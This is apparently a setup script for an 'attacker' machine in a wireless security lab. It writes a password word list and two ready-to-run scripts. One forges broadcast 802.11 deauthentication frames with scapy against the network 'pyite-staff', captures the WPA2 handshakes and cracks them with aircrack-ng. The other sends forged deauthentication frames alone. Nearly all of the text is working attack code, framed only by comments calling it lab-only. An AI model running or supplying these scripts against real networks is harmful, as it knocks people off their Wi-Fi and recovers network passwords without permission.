#!/bin/sh
# attacker: a machine within radio range. For this lab only. It drops a readable word list and the
# capture-and-crack script the lab runs; nothing starts on its own.
sysctl -qw net.ipv6.conf.all.disable_ipv6=1 2>/dev/null
cat > /root/wordlist.txt <<'W'
123456
password
qwerty
letmein
football
iloveyou
admin
welcome
monkey
dragon
summer2024
winter2023
password1
changeme
hunter2
baseball
superman
trustno1
sunshine
princess
W
cat > /root/crack-wifi.sh <<'S'
#!/bin/sh
# Capture a WPA2 4-way handshake off the air and try a word-list attack on it. For this lab only;
# the frames never leave the lab. Steps: sniff a beacon to learn the AP's BSSID, forge a broadcast
# deauthentication so the clients reconnect (WPA2 without PMF honours it), capture the handshakes on
# the monitor radio, then run aircrack-ng with the word list.
SSID=pyite-staff
rm -f /tmp/hs.pcap /tmp/wpa2key
timeout 25 tcpdump -i mon0 -U -w /tmp/hs.pcap >/dev/null 2>&1 &
TCPD=$!
sleep 2
python3 - "$SSID" <<'PY'
import sys
from scapy.all import RadioTap, Dot11, Dot11Beacon, Dot11Elt, Dot11Deauth, sniff, sendp, conf
conf.verb = 0
ssid = sys.argv[1]; found = {}
def grab(p):
    if p.haslayer(Dot11Beacon):
        e = p.getlayer(Dot11Elt)
        while isinstance(e, Dot11Elt):
            if e.ID == 0 and e.info.decode(errors="ignore") == ssid:
                found["b"] = p.addr3
                return True
            e = e.payload.getlayer(Dot11Elt)
    return False
sniff(iface="mon0", lfilter=lambda p: p.haslayer(Dot11Beacon), stop_filter=grab, timeout=8)
b = found.get("b")
if not b:
    print("no beacon seen for", ssid); sys.exit(0)
print("AP BSSID is", b)
pkt = RadioTap()/Dot11(addr1="ff:ff:ff:ff:ff:ff", addr2=b, addr3=b)/Dot11Deauth(reason=7)
sendp(pkt, iface="mon0", count=20, inter=0.1)
print("sent 20 forged deauthentication frames")
PY
sleep 8
kill $TCPD 2>/dev/null; sleep 1
echo "EAPOL frames captured: $(timeout 10 tcpdump -nn -r /tmp/hs.pcap ether proto 0x888e 2>/dev/null | wc -l)"
timeout 30 aircrack-ng -w /root/wordlist.txt -e "$SSID" -l /tmp/wpa2key /tmp/hs.pcap </dev/null 2>&1 | tail -6
[ -s /tmp/wpa2key ] && echo "RESULT: KEY FOUND = $(cat /tmp/wpa2key)" || echo "RESULT: no key found in the word list"
S
chmod +x /root/crack-wifi.sh
cat > /root/deauth.sh <<'S'
#!/bin/sh
# Forge a broadcast deauthentication from the AP. For this lab only. A client without Protected
# Management Frames obeys it and reconnects; a WPA3-SAE client with PMF logs it as unprotected and stays.
SSID=pyite-staff
python3 - "$SSID" <<'PY'
import sys
from scapy.all import RadioTap, Dot11, Dot11Beacon, Dot11Elt, Dot11Deauth, sniff, sendp, conf
conf.verb = 0
ssid = sys.argv[1]; found = {}
def grab(p):
    if p.haslayer(Dot11Beacon):
        e = p.getlayer(Dot11Elt)
        while isinstance(e, Dot11Elt):
            if e.ID == 0 and e.info.decode(errors="ignore") == ssid:
                found["b"] = p.addr3
                return True
            e = e.payload.getlayer(Dot11Elt)
    return False
sniff(iface="mon0", lfilter=lambda p: p.haslayer(Dot11Beacon), stop_filter=grab, timeout=8)
b = found.get("b")
if not b:
    print("no beacon seen for", ssid); sys.exit(0)
print("AP BSSID is", b)
pkt = RadioTap()/Dot11(addr1="ff:ff:ff:ff:ff:ff", addr2=b, addr3=b)/Dot11Deauth(reason=7)
sendp(pkt, iface="mon0", count=20, inter=0.1)
print("sent 20 forged broadcast deauthentication frames")
PY
S
chmod +x /root/deauth.sh
